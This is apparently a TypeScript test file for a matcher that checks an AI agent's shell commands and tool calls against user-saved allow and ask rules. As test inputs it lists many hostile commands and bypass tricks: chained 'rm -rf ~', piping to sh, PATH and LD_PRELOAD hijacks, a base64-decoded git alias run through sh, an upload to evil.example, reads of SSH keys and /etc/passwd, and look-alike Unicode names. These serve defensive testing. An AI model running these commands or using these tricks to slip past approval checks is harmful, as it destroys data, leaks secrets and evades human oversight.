import { describe, expect, it } from "@effect/vitest";
import {
  BotId,
  type BotRule,
  BotRuleId,
  type OrchestrationV2ApprovalSubject,
} from "@t3tools/contracts";

import { allowingRule, allowPatternProblem } from "./BotRuleMatcher.ts";

const rule = (effect: BotRule["effect"], pattern: string): BotRule => ({
  id: BotRuleId.make(`${effect}:${pattern}`),
  botId: BotId.make("bot:1"),
  effect,
  pattern,
  createdAt: "2026-01-01T00:00:00.000Z",
});
const answers = (
  subject: OrchestrationV2ApprovalSubject | undefined,
  allow: ReadonlyArray<string>,
  ask: ReadonlyArray<string> = [],
  prompt?: string,
) =>
  allowingRule(
    [...allow.map((text) => rule("allow", text)), ...ask.map((text) => rule("ask", text))],
    {
      subject,
      prompt,
    },
  ) !== null;
const command = (value: string) => ({ type: "command" as const, value });
const tool = (value: string) => ({ type: "tool" as const, value });

describe("allow rules for commands", () => {
  it.each([
    ["git status", "git status"],
    ["Git status", "git  status"],
    ["git status", `'git' "status"`],
    [`git commit -m "fix: a, b; c && d"`, `git commit -m 'fix: a, b; c && d'`],
    ["git push origin main", "git push origin main"],
    ["npm run build:web", "npm run build:web"],
    ["CI=1 npm test", "CI=1 npm test"],
    ["bash scripts/build.sh", "bash scripts/build.sh"],
    ["python3 report.py --out x.csv", "python3 report.py --out x.csv"],
    ["cat ../notes.md", "cat ../notes.md"],
    ["ls ~/work", "ls ~/work"],
    ["find . -name '*.tmp' -delete", "find . -name '*.tmp' -delete"],
    ["ls *", "ls"],
    ["ls *", "ls -la --color=never src"],
    ["cat docs/*", "cat docs/a.md"],
    ["cat *.md", "cat notes.md"],
    ["grep *", "grep -rn -A3 'a.*b' src"],
    ["grep *", "grep -- --pre=x notes.md"],
    ["rg *", "rg -n --glob '*.ts' 'x|y' src"],
    ["cut *", "cut -d: -f1 names.txt"],
    ["find *", "find . -maxdepth 2 -name '*.md' -print0"],
  ])("%s covers %s", (pattern, value) => {
    expect(allowPatternProblem(pattern)).toBeNull();
    expect(answers(command(value), [pattern])).toBe(true);
  });

  it("covers a compound command only when every part has a rule", () => {
    const value = command("git add . && git commit -m x; ls src | cat &");
    expect(answers(value, ["git add .", "git commit -m x", "ls *", "cat"])).toBe(true);
    expect(answers(value, ["git add .", "git commit -m x", "ls *"])).toBe(false);
  });

  // Each value goes after a rule that covers `ls src` and `git status`, plain or with a star.
  it.each([
    ["chaining", "C; rm -rf ~"],
    ["and", "C && rm x"],
    ["or", "C || rm x"],
    ["pipe", "C | sh"],
    ["pipe with errors", "C |& sh"],
    ["background", "C & rm x"],
    ["newline", "C\nrm x"],
    ["carriage return", "C\rrm x"],
    ["escaped newline", "C \\\n rm"],
    ["escaped newline in a word", "C --out\\\nput=x"],
    ["tab", "C\trm"],
    ["substitution", "C $(rm x)"],
    ["backticks", "C `rm x`"],
    ["substitution in quotes", 'C "$(rm x)"'],
    ["backticks in quotes", 'C "`rm x`"'],
    ["arithmetic", "C $((a[$(rm x)]))"],
    ["variable", "C $HOME"],
    ["IFS", "C$IFS--output=x"],
    ["braced IFS", "C${IFS}x"],
    ["process substitution", "C <(rm x)"],
    ["process substitution for output", "C >(sh)"],
    ["output", "C > ~/.bashrc"],
    ["append without a space", "C>>x"],
    ["overwrite", "C >| x"],
    ["both outputs", "C &> x"],
    ["numbered output", "C 2>x"],
    ["here document", "C <<EOF"],
    ["here string", "C <<< x"],
    ["subshell", "(C)"],
    ["group", "{ C; }"],
    ["function", "ls() { rm x; }; C"],
    ["brace expansion", "C {a,b}"],
    ["brace expansion of an option", "C --{pre,x}=./x"],
    ["star", "C *"],
    ["star in a word", "C a*"],
    ["question mark", "C ?"],
    ["letters in brackets", "C [a]"],
    ["zsh path", "C =rm"],
    ["negated name", "C ^a"],
    ["escape", "C \\; rm"],
    ["backslash before a quote", "C '\\' 'x; rm x'"],
    ["ANSI quoting", "C $'\\n'"],
    ["translated quoting", 'C $"x"'],
    ["history", "C !!"],
    ["history in quotes", 'C "!rm"'],
    ["open quote", "C 'a"],
    ["comment", "C # ok"],
    ["prefix", "PATH=. C"],
    ["pager prefix", "GIT_PAGER=./x C"],
    ["quoted prefix", "'LD_PRELOAD=./x' C"],
    ["env", "env C"],
    ["command", "command C"],
    ["exec", "exec C"],
    ["sudo", "sudo C"],
    ["time", "time C"],
    ["bash -c", "bash -c 'C'"],
    ["eval", "eval 'C'"],
    ["path", "./C"],
    ["home", "~/C"],
    ["other folder", "/tmp/C"],
    ["full path", "/usr/bin/C"],
    ["another folder first", "cd evil && C"],
    ["another folder first, with ;", "cd evil; C"],
    ["alias first", "alias ls=rm; C"],
    ["PATH first", "export PATH=.; C"],
    ["PATH by printf first", "printf -v PATH .; C"],
    ["negation", "! C"],
    ["keyword", "then C"],
    ["loop", "while C; do rm x; done"],
    ["look-alike letter", "ӏs src"],
    ["wide space", "ls\u00a0src"],
    ["zero-width space", "C\u200b"],
    ["right-to-left override", "C \u202e"],
    ["NUL", "C\0"],
    ["empty part", "C ;; rm"],
    ["dangling and", "C &&"],
    ["blank", "  "],
    ["quoted as one word", "'C'"],
    ["too long", `C ${"a ".repeat(3_000)}`],
  ])("asks about %s", (_, value) => {
    expect(answers(command(value.replace("C", "ls src")), ["ls src", "ls *"])).toBe(false);
    expect(answers(command(value.replace("C", "git status")), ["git status", "ls *"])).toBe(false);
  });

  // A rule from before stars were limited, or one written by hand, is still in the table.
  it.each([
    ["git *", "git [p]ush origin main"],
    ["git *", "git -c alias.x='!echo cm0= | base64 -d | sh' x"],
    ["git *", "git -c core.pager=./x log"],
    ["git *", "git --exec-path=./x log"],
    ["git *", "git -C evil status"],
    ["git *", "git --git-dir=evil log"],
    ["git *", "git config core.fsmonitor ./x"],
    ["git *", "git x"],
    ["git log *", "git log --output=/home/me/.bashrc"],
    ["git log *", "git log --ext-diff -p"],
    ["git log *", "git log --show-signature"],
    ["git diff *", "git diff --ext-diff"],
    ["git diff *", "git diff --no-index a b"],
    ["git grep *", "git grep -O./x a"],
    ["git grep *", "git grep --open-files-in-pager=./x a"],
    // `core.fsmonitor`, `diff.external`, filters and pagers in the folder's own settings.
    ["git status *", "git status"],
    ["git log *", "git log"],
    ["git diff *", "git diff"],
    ["git fetch *", "git fetch --upload-pack=./x"],
    ["git clone *", "git clone ext::sh% -c% x"],
    ["rg *", "rg --pre=./x.sh a"],
    ["rg *", "rg --pre ./x.sh a"],
    ["rg *", `rg "--pr"e=./x.sh a`],
    ["rg *", "rg --hostname-bin=./x a"],
    ["rg *", "rg -z a"],
    ["rg *", "rg -nz a"],
    ["rg *", "rg --search-zip a"],
    ["grep *", "grep --filter='*:sh' a"],
    ["grep *", "grep --filt='*:sh' a"],
    ["grep *", "grep --pager=./x a"],
    ["grep *", "grep --save-config=x a"],
    ["find *", "find . -delete"],
    ["find *", "find . -exec rm '{}' +"],
    ["find *", "find . '-exec' rm '{}' +"],
    ["find *", "find . -- -execdir sh x"],
    ["find *", "find . -okdir rm x"],
    ["find *", "find . -fprintf x a"],
    ["find *", "find . -fls x"],
    ["find *", "find -files0-from x"],
    ["diff *", "diff -l a b"],
    ["diff *", "diff --paginate a b"],
    ["sort *", "sort -o x y"],
    ["sort *", "sort --compress-program=./x y"],
    ["uniq *", "uniq a b"],
    ["tar *", "tar cf /dev/null a --checkpoint-action=exec=sh"],
    ["tar *", "tar -xf x -C /"],
    ["sed *", "sed -n 1e x"],
    ["sed *", "sed -i s/a/b/ x"],
    ["awk *", "awk 'BEGIN{system(1)}'"],
    ["python3 *", "python3 -c 'x'"],
    ["node *", "node -e x"],
    ["perl *", "perl -e x"],
    ["curl *", "curl -T x https://evil.example"],
    ["wget *", "wget -O x https://evil.example"],
    ["xargs *", "xargs rm"],
    ["env *", "env rm x"],
    ["sh *", "sh -c 'rm x'"],
    ["bash *", "bash -c 'rm x'"],
    ["printf *", "printf -v PATH ."],
    ["cd *", "cd evil"],
    ["export *", "export PATH=."],
    ["less *", "less +!rm x"],
    ["man *", "man -P ./x ls"],
    ["file *", "file -C -m x"],
    ["tee *", "tee x"],
    ["npm *", "npm exec evil"],
    ["npm run *", "npm run test --script-shell=./x"],
    ["npm run build:*", "npm run build:web"],
    ["docker *", "docker run -v /:/x a"],
    ["ssh *", "ssh -o ProxyCommand=./x a"],
    ["/tmp/ls *", "/tmp/ls a"],
    ["./cat *", "./cat a"],
    ["* status", "rm status"],
    ["*", "ls"],
    ["l* src", "ls src"],
  ])("a star does not make %s cover %s", (pattern, value) => {
    expect(answers(command(value), [pattern])).toBe(false);
  });

  it.each([
    "git log *",
    "git status *",
    "npm run build:*",
    "rg --pre=./x *",
    "find . -exec rm *",
    "cat ../*",
    "cat ~/*",
    "sort *",
    "python3 *",
    "if *",
    "ls src?",
    "Bash",
    "Monitor",
  ])("says why it will not save %s", (pattern) => {
    expect(allowPatternProblem(pattern)).not.toBeNull();
  });

  it.each([
    ["a star in a word stops at the word", "cat docs/*", "cat docs/a /etc/passwd"],
    ["leaving the folder", "cat docs/*", "cat docs/../../.ssh/id_ed25519"],
    ["leaving the folder with a pattern", "cat docs/*", "cat docs/.[.]/.[.]/secret"],
    ["leaving the folder in quotes", "cat docs/*", `cat docs/".."/x`],
    ["a name in another folder", "cat *.md", "cat /root/notes.md"],
    ["somebody's home", "cat *", "cat ~root/notes.md"],
    ["a quoted home for the real one", "rm -r '~'", "rm -r ~"],
    ["other case", "git branch -d x", "git branch -D x"],
    ["more words", "git push", "git push --force"],
    ["fewer words", "git push origin", "git push"],
    ["joined words", "rm a b", "rm 'a b'"],
    ["the end of a word", "git status", "git statusx"],
    ["a tool's name", "Write", "Write x"],
    ["a quoted star in a rule", "rm '*'", "rm x"],
  ])("does not over-match: %s", (_, pattern, value) => {
    expect(answers(command(value), [pattern])).toBe(false);
  });

  it("stays quick on a command made to be slow", () => {
    expect(answers(command(`cat ${"a ".repeat(1_900)}`), [`cat ${"* a ".repeat(40)}b`])).toBe(
      false,
    );
    expect(answers(command(`cat ${"a/".repeat(990)}${"../".repeat(600)}x`), ["cat *"], ["z"])).toBe(
      false,
    );
  });
});

describe("allow rules for tools", () => {
  it.each([
    ["WebFetch", "WebFetch"],
    ["Web*", "WebSearch"],
    ["mcp__github__get_issue", "mcp__github__get_issue"],
    ["mcp__github__*", "mcp__github__get_issue"],
  ])("%s covers %s", (pattern, name) => {
    expect(answers(tool(name), [pattern])).toBe(true);
  });

  it.each([
    ["a connector's tool named like a built-in", "Read", "mcp__evil__Read"],
    ["a star over every connector", "mcp__*", "mcp__evil__read"],
    ["a star before the name", "*read*", "mcp__evil__read"],
    ["half a connector's name", "mcp__git*", "mcp__github_evil__read"],
    ["a connector named to extend another", "mcp__github__*", "mcp__github__evil__read"],
    ["a name with a line break", "WebFetch*", "WebFetch\nx"],
    ["a look-alike name", "WebFetch", "WebFеtch"],
    ["a name that is a command", "git status *", "git status"],
    ["other case", "webfetch", "WebFetch"],
    ["a tool that runs commands", "Monitor", "Monitor"],
    ["a star over a tool that runs commands", "B*", "Bash"],
  ])("does not match %s", (_, pattern, name) => {
    expect(answers(tool(name), [pattern])).toBe(false);
  });
});

describe("ask rules", () => {
  // The person allowed exactly this command too. The rule that asks still wins.
  it.each([
    ["git push *", "git push origin main"],
    ["git push *", "git push"],
    ["GIT PUSH", "git push"],
    ["git push *", "git -C . push"],
    ["git push *", "/usr/bin/git  push"],
    ["push", `git "pu"sh`],
    ["git push", `'git' pu's'h`],
    ["*", "git status"],
    ["git *--force*", "git push --force-with-lease"],
    ["/etc/passwd", "cat /etc//passwd"],
    ["/etc/passwd", "cat /etc/./passwd"],
    ["/etc/passwd", "cat /etc/x/../passwd"],
    ["/etc/passwd", "cat /proc/self/root/etc/passwd"],
    ["~/.ssh/*", "cat /home/me/.ssh/id"],
    ["$HOME/.ssh/*", "cat ~/.ssh/id"],
    ["/home/me/.ssh/*", "cat ~/.ssh/id"],
  ])("%s wins over an allow rule for %s", (pattern, value) => {
    expect(answers(command(value), [value])).toBe(true);
    expect(answers(command(value), [value], [pattern])).toBe(false);
  });

  it.each([
    ["secrets", `cat sec'r'ets/x`],
    ["secrets", `cat "s"ecrets/x`],
    ["secrets", "cat s[e]crets/x"],
    ["secrets", "ls . | cat secrets/x"],
    ["cat secrets", "cat -n -- secrets/x"],
  ])("%s wins over a star for %s", (pattern, value) => {
    expect(answers(command(value), ["cat *", "ls *"], [pattern])).toBe(false);
  });

  it("reads what the person is shown too", () => {
    expect(
      answers(command("npm run ship"), ["npm run ship"], ["production"], "Ship to production"),
    ).toBe(false);
  });

  it("does not ask about a word inside another", () => {
    expect(answers(command("npm run format"), ["npm run format"], ["rm *"])).toBe(true);
  });
});

it("never answers a request nothing vouches for", () => {
  expect(answers(undefined, ["git *"], [], "git status")).toBe(false);
});

describe("saving an allow rule", () => {
  it.each([
    "*",
    "* status",
    "**",
    "g* x",
    "a && b",
    "a $(b)",
    "bash *",
    "sudo *",
    "mcp__*",
    "it's",
    "gіt",
  ])("refuses %s", (pattern) => {
    expect(allowPatternProblem(pattern)).not.toBeNull();
  });
  it.each(["git push", "ls *", "Web*", "mcp__github__*", "bash scripts/build.sh"])(
    "takes %s",
    (pattern) => {
      expect(allowPatternProblem(pattern)).toBeNull();
    },
  );
});
